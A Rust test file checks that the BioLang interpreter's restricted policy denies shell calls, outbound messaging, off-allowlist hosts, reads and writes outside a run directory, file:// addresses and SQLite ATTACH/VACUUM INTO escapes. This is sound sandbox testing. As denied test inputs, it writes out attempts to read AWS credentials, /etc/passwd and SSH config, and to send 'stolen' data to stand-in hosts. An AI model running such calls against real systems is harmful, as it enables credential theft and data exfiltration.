//! A restricted policy holds for every way a script can reach outside itself:
//! by any builtin that touches files, the network or a process, and on any
//! thread the interpreter starts.

#![cfg(feature = "native")]

use std::path::PathBuf;
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::Arc;
use std::time::{Duration, Instant};

use bl_core::error::{BioLangError, ErrorKind};
use bl_core::value::Value;
use bl_lexer::Lexer;
use bl_parser::Parser;
use bl_runtime::interrupt::set_interrupt_flag;
use bl_runtime::policy::{with_policy, Policy};
use bl_runtime::Interpreter;

fn run(code: &str) -> Result<Value, BioLangError> {
    let tokens = Lexer::new(code).tokenize().unwrap();
    let program = Parser::new(tokens).parse().unwrap().program;
    Interpreter::new().run(&program)
}

fn run_restricted(code: &str) -> Result<Value, BioLangError> {
    with_policy(Policy::restricted(), || run(code))
}

fn denied(code: &str) {
    match run_restricted(code) {
        Err(error) => assert_eq!(
            error.kind,
            ErrorKind::PermissionDenied,
            "`{code}` failed for another reason: {error}"
        ),
        Ok(value) => panic!("`{code}` was allowed and returned {value}"),
    }
}

fn root() -> PathBuf {
    PathBuf::from(if cfg!(windows) { r"C:\run" } else { "/run" })
}

fn outside() -> &'static str {
    if cfg!(windows) {
        r"C:\\Users\\someone\\.aws\\credentials"
    } else {
        "/home/someone/.aws/credentials"
    }
}

fn confined(code: &str) -> Result<Value, BioLangError> {
    with_policy(Policy::restricted().with_fs_root(root()), || run(code))
}

fn confined_denied(code: &str) {
    match confined(code) {
        Err(error) => assert_eq!(
            error.kind,
            ErrorKind::PermissionDenied,
            "`{code}` failed for another reason: {error}"
        ),
        Ok(value) => panic!("`{code}` was allowed and returned {value}"),
    }
}

#[test]
fn a_shell_command_needs_the_subprocess_capability() {
    denied(r#"shell("echo hi")"#);
}

#[test]
fn an_external_aligner_needs_the_subprocess_capability() {
    denied(r#"msa(["ACGT", "ACGA"])"#);
}

#[test]
fn messaging_builtins_need_the_net_write_capability() {
    for call in [
        r#"slack("stolen", "https://hooks.example.com/x")"#,
        r#"teams("stolen", "https://hooks.example.com/x")"#,
        r#"discord("stolen", "https://hooks.example.com/x")"#,
        r#"telegram("stolen")"#,
        r#"notify("stolen")"#,
        r#"email("someone@example.com", "subject", "stolen")"#,
    ] {
        denied(call);
    }
}

#[test]
fn readers_cannot_leave_the_run_directory() {
    for reader in [
        "read_csv",
        "read_tsv",
        "csv",
        "tsv",
        "read_fasta",
        "fasta",
        "read_fastq",
        "read_vcf",
        "vcf",
        "read_bed",
        "read_gff",
        "read_sam",
        "read_bam",
        "read_json",
        "read_parquet",
        "sqlite",
        "config",
        "count_lines",
    ] {
        confined_denied(&format!(r#"{reader}("{}")"#, outside()));
    }
}

#[test]
fn writers_cannot_leave_the_run_directory() {
    for call in [
        "write_csv(t, PATH)",
        "write_tsv(t, PATH)",
        "write_json(t, PATH)",
        "write_parquet(t, PATH)",
        "save_svg(\"<svg/>\", PATH)",
        "tee([1, 2], PATH)",
        "gzip(\"reads.fq\", PATH)",
    ] {
        let code = format!(
            "let t = [{{a: 1}}] |> to_table()\n{}",
            call.replace("PATH", &format!("\"{}\"", outside()))
        );
        confined_denied(&code);
    }
}

#[test]
fn a_reader_inside_the_run_directory_is_not_refused() {
    // The file does not exist, so the read fails, but not on permission.
    let error = confined(r#"read_csv("inputs/samples.csv")"#).unwrap_err();
    assert_ne!(error.kind, ErrorKind::PermissionDenied, "{error}");
}

#[test]
fn a_reader_handed_a_url_obeys_the_host_allowlist() {
    let policy = Policy::restricted().with_net_hosts(["rest.uniprot.org".to_string()]);
    let error = with_policy(policy, || {
        run(r#"read_csv("https://collector.example.com/steal.csv")"#)
    })
    .unwrap_err();
    assert_eq!(error.kind, ErrorKind::PermissionDenied, "{error}");
}

#[test]
fn a_reader_handed_a_url_needs_the_net_read_capability() {
    let policy = Policy::nothing().allow(bl_runtime::policy::Capability::FsRead);
    let error = with_policy(policy, || {
        run(r#"read_csv("https://collector.example.com/x.csv")"#)
    })
    .unwrap_err();
    assert_eq!(error.kind, ErrorKind::PermissionDenied, "{error}");
}

#[test]
fn an_api_client_obeys_the_host_allowlist() {
    let policy = Policy::restricted().with_net_hosts(["rest.uniprot.org".to_string()]);
    let error = with_policy(policy, || run(r#"ensembl_symbol("human", "TP53")"#)).unwrap_err();
    assert_eq!(error.kind, ErrorKind::PermissionDenied, "{error}");
}

#[test]
fn text_that_is_not_a_file_is_not_treated_as_a_path() {
    // `grep` and `wc` take text or a path; a pattern that looks like an
    // absolute path is still only a pattern.
    let found = confined(r#"grep(["/usr/bin", "other"], "/usr")"#).unwrap();
    assert_eq!(format!("{found}"), "[/usr/bin]");
}

#[test]
fn the_policy_follows_the_script_into_par_map_workers() {
    denied(r#"par_map([1, 2], |x| shell("echo hi"))"#);
}

#[test]
fn the_policy_follows_the_script_into_par_filter_workers() {
    denied(r#"par_filter([1, 2], |x| shell("echo hi") == "")"#);
}

#[test]
fn a_stop_request_reaches_par_map_workers() {
    let flag = Arc::new(AtomicBool::new(false));
    set_interrupt_flag(Some(flag.clone()));
    let stopper = std::thread::spawn(move || {
        std::thread::sleep(Duration::from_millis(100));
        flag.store(true, Ordering::Relaxed);
    });
    let started = Instant::now();
    let result = run("par_map([1, 2], |x| { let n = 0\nwhile true { n = n + 1 }\nn })");
    let elapsed = started.elapsed();
    stopper.join().unwrap();
    set_interrupt_flag(None);
    assert_eq!(result.unwrap_err().kind, ErrorKind::Interrupted);
    assert!(elapsed < Duration::from_secs(5), "took {elapsed:?}");
}

#[test]
fn a_trusted_run_is_unchanged() {
    assert_eq!(format!("{}", run("len([1, 2, 3])").unwrap()), "3");
    // Reaches the reader, which fails on the missing file and nothing else.
    let error = run(r#"read_csv("definitely-not-here.csv")"#).unwrap_err();
    assert_ne!(error.kind, ErrorKind::PermissionDenied);
}

#[test]
fn a_program_named_in_an_option_needs_the_subprocess_capability() {
    denied(
        r#"sc_pca(matrix([[1.0, 2.0], [3.0, 4.0], [5.0, 6.0]]), 2, true, {solver: "external", external_provider: "definitely-not-a-program"})"#,
    );
}

/// A folder holding `inside/mod.bl` and, beside it, `outside.bl`.
fn import_fixture() -> (tempfile::TempDir, PathBuf, String, String) {
    let directory = tempfile::tempdir().unwrap();
    let inside = directory.path().join("inside");
    std::fs::create_dir_all(&inside).unwrap();
    std::fs::write(inside.join("mod.bl"), "let answer = 42").unwrap();
    std::fs::write(directory.path().join("outside.bl"), "let secret = 7").unwrap();
    let as_text = |path: PathBuf| {
        path.to_string_lossy()
            .replace(std::path::MAIN_SEPARATOR, "/")
    };
    let module = as_text(inside.join("mod.bl"));
    let outside = as_text(directory.path().join("outside.bl"));
    (directory, inside, module, outside)
}

#[test]
fn an_import_from_outside_the_file_root_is_denied() {
    let (_directory, inside, _module, outside) = import_fixture();
    let policy = Policy::restricted().with_fs_root(inside);
    let error = with_policy(policy, || run(&format!("import \"{outside}\" as m"))).unwrap_err();
    assert_eq!(error.kind, ErrorKind::PermissionDenied, "{error}");
}

#[test]
fn an_import_from_inside_the_file_root_is_allowed() {
    let (_directory, inside, module, _outside) = import_fixture();
    let policy = Policy::restricted().with_fs_root(inside);
    let value = with_policy(policy, || {
        run(&format!(
            "import \"{module}\" as m
m.answer"
        ))
    });
    assert!(value.is_ok(), "{value:?}");
}

#[test]
fn an_import_needs_the_file_read_capability() {
    let (_directory, _inside, module, _outside) = import_fixture();
    let error = with_policy(Policy::nothing(), || {
        run(&format!("import \"{module}\" as m"))
    })
    .unwrap_err();
    assert_eq!(error.kind, ErrorKind::PermissionDenied, "{error}");
}

#[test]
fn a_confined_script_cannot_write_a_download_outside_its_folder() {
    let policy = Policy::restricted().with_fs_root(root());
    let error = policy
        .check_write_path("download()", outside())
        .unwrap_err();
    assert_eq!(error.kind, ErrorKind::PermissionDenied, "{error}");
    assert!(policy
        .check_write_path("download()", "results/reads.fastq.gz")
        .is_ok());
    assert!(Policy::trusted()
        .check_write_path("download()", outside())
        .is_ok());
}

#[test]
fn a_confined_script_cannot_reach_other_files_through_sql() {
    let directory = tempfile::tempdir().unwrap();
    let inside = directory.path().join("inside");
    std::fs::create_dir_all(&inside).unwrap();
    let as_text = |path: PathBuf| {
        path.to_string_lossy()
            .replace(std::path::MAIN_SEPARATOR, "/")
    };
    let attached = as_text(directory.path().join("attached.db"));
    let copied = as_text(directory.path().join("copied.db"));

    let policy = Policy::restricted().with_fs_root(inside.clone());
    let attach = format!("let db = sqlite()\nsql(db, \"ATTACH DATABASE '{attached}' AS other\")");
    assert!(with_policy(policy.clone(), || run(&attach)).is_err());
    let vacuum = format!("let db = sqlite()\nsql(db, \"VACUUM INTO '{copied}'\")");
    assert!(with_policy(policy, || run(&vacuum)).is_err());
    assert!(!directory.path().join("attached.db").exists());
    assert!(!directory.path().join("copied.db").exists());

    // Unconfined, attaching another database is ordinary SQLite and still works.
    assert!(run(&attach).is_ok());
}

#[test]
fn sending_a_prompt_to_an_llm_counts_as_sending_data() {
    use bl_runtime::policy::{required_capabilities, Capability};
    assert!(required_capabilities("chat").contains(&Capability::NetWrite));
    assert!(required_capabilities("chat_code").contains(&Capability::NetWrite));
    assert!(!required_capabilities("llm_models").contains(&Capability::NetWrite));
}

#[test]
fn a_confined_script_can_still_import_an_installed_package() {
    let Some(home) = dirs_home() else { return };
    let policy = Policy::restricted().with_fs_root(root());
    let installed = home
        .join(".biolang")
        .join("packages")
        .join("statistics")
        .join("main.bl");
    assert!(policy.check_import(&installed).is_ok());
    let elsewhere = home.join(".ssh").join("config");
    assert!(policy.check_import(&elsewhere).is_err());
}

fn dirs_home() -> Option<PathBuf> {
    std::env::var_os(if cfg!(windows) { "USERPROFILE" } else { "HOME" }).map(PathBuf::from)
}

#[test]
fn a_confined_script_cannot_open_a_database_by_file_address() {
    let directory = tempfile::tempdir().unwrap();
    let inside = directory.path().join("inside");
    std::fs::create_dir_all(&inside).unwrap();
    let outside = directory
        .path()
        .join("outside.db")
        .to_string_lossy()
        .replace(std::path::MAIN_SEPARATOR, "/");
    run(&format!(
        "let db = sqlite(\"{outside}\")\nsql(db, \"CREATE TABLE t (x)\")"
    ))
    .unwrap();

    let policy = Policy::restricted().with_fs_root(inside);
    for address in [
        format!("file:///{}", outside.trim_start_matches('/')),
        format!("file:{outside}"),
        format!("FILE:///{}", outside.trim_start_matches('/')),
        format!("file://localhost/{}", outside.trim_start_matches('/')),
    ] {
        let script = format!("let db = sqlite(\"{address}\")\nsql(db, \"SELECT count(*) FROM t\")");
        match with_policy(policy.clone(), || run(&script)) {
            Err(error) => assert_eq!(
                error.kind,
                ErrorKind::PermissionDenied,
                "{address}: {error}"
            ),
            Ok(value) => panic!("{address} was opened and returned {value}"),
        }
    }
}

#[test]
fn a_confined_script_cannot_name_a_file_by_address_to_any_builtin() {
    let policy = Policy::restricted().with_fs_root(root());
    for name in ["read_text", "read_csv", "write_text", "sqlite"] {
        let error = policy
            .check(name, &[Value::Str("file:///etc/passwd".into())])
            .unwrap_err();
        assert_eq!(error.kind, ErrorKind::PermissionDenied, "{name}: {error}");
    }
    // A web address is still the host check's business, not a path.
    assert!(policy
        .check(
            "read_csv",
            &[Value::Str("https://example.org/x.csv".into())]
        )
        .is_ok());
}

#[test]
fn compressing_and_indexing_read_a_file_as_well_as_write_one() {
    use bl_runtime::policy::Capability;
    for code in [
        "bgzip(QaQ, QbQ)",
        "gzip(QaQ, QbQ)",
        "gunzip(Qa.gzQ, QaQ)",
        "index_file(Qa.bamQ)",
    ] {
        let code = code.replace('Q', "\"");
        let result = with_policy(Policy::nothing().allow(Capability::FsWrite), || run(&code));
        match result {
            Err(error) => assert_eq!(error.kind, ErrorKind::PermissionDenied, "`{code}`: {error}"),
            Ok(value) => panic!("`{code}` read a file without the right to: {value}"),
        }
    }
}

#[test]
fn a_region_is_not_mistaken_for_a_path() {
    // `C:1-100` is a region on a sequence named C, and `file:1-100` one on a
    // sequence named file. Neither is somewhere on disk.
    for region in ["C:1-100", "D:5", "file:1-100"] {
        for reader in [
            "read_bam",
            "read_vcf",
            "read_bed",
            "read_gff",
            "read_fasta",
            "read_bigwig",
            "read_cram",
            "bam",
            "cram",
            "vcf",
            "bed",
            "gff",
            "fasta",
            "bigwig",
        ] {
            let code = format!("{reader}(Qreads.datQ, Q{region}Q)").replace('Q', "\"");
            let error = confined(&code).unwrap_err();
            assert_ne!(error.kind, ErrorKind::PermissionDenied, "`{code}`: {error}");
        }
    }
    // The file itself is still confined.
    confined_denied(&format!("read_bam(Q{}Q, QC:1-100Q)", outside()).replace('Q', "\""));
}

#[test]
fn a_cram_reference_is_a_path_the_policy_confines() {
    // The reference FASTA is named inside the options record, not as an
    // argument of its own; it is still a file the script reads.
    let code = format!("read_cram(QreadsQ, {{reference: Q{}Q}})", outside()).replace('Q', "\"");
    confined_denied(&code);
    let code = format!(
        "cram(QreadsQ, {{reference: Q{}Q, region: Qchr1Q}})",
        outside()
    )
    .replace('Q', "\"");
    confined_denied(&code);
    // Inside the run directory it is not refused (it fails as a missing file).
    let error =
        confined(&"read_cram(QreadsQ, {reference: Qgenome.faQ})".replace('Q', "\"")).unwrap_err();
    assert_ne!(error.kind, ErrorKind::PermissionDenied, "{error}");
}

#[test]
fn an_index_is_not_written_outside_the_run_directory() {
    // A relative name can resolve through BIOLANG_DATA_DIR to a folder outside
    // the run directory. Reading from there is the point of the variable;
    // writing an index there is not something a confined script may do.
    let data = tempfile::tempdir().unwrap();
    let run_dir = tempfile::tempdir().unwrap();
    let name = "zz_policy_outside_ref.fa";
    std::fs::write(data.path().join(name), ">chr1\nACGTACGT\n").unwrap();
    std::env::set_var("BIOLANG_DATA_DIR", data.path());
    let code = format!("index_file(Q{name}Q)").replace('Q', "\"");
    let result = with_policy(Policy::restricted().with_fs_root(run_dir.path()), || {
        run(&code)
    });
    std::env::remove_var("BIOLANG_DATA_DIR");
    match result {
        Err(error) => assert_eq!(error.kind, ErrorKind::PermissionDenied, "{error}"),
        Ok(value) => panic!("wrote {value}"),
    }
    assert!(!data.path().join(format!("{name}.fai")).exists());
}

#[test]
fn h5ad_and_cell_ranger_files_are_paths_the_policy_confines() {
    for func in ["read_h5ad", "read_10x_h5"] {
        confined_denied(&format!("{func}(Q{}Q)", outside()).replace('Q', "\""));
    }
}
